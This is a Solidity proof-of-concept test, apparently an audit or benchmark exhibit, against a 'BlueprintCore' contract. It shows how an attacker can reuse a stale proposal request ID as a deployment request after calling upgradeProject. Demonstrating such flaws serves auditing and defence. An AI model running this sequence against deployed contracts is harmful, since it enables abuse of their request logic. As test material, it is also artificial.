// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_211_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(123));
        string memory rec = "rec";
        string memory url = "https://example.com";

        vm.startPrank(attacker);

        // 1. Create project and first proposal request
        bytes32 req1 = blueprint.createProjectIDAndProposalRequest(pid, rec, url);

        // 2. Reset proposal request ID via upgradeProject
        blueprint.upgradeProject(pid);

        // 3. Attempt a second proposal request for the same project
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                BlueprintCore.createProjectIDAndProposalRequest.selector, pid, rec, url
            )
        );

        // 4. Attempt to use the stale first proposal requestID as a deployment request
        (bool ok3,) = address(blueprint).call(
            abi.encodeWithSelector(
                BlueprintCore.submitDeploymentRequest.selector, pid, req1
            )
        );

        vm.stopPrank();

        assertTrue(ok2, "second proposal request after upgradeProject failed");
        assertTrue(ok3, "stale proposal requestID was not accepted");
    }
}
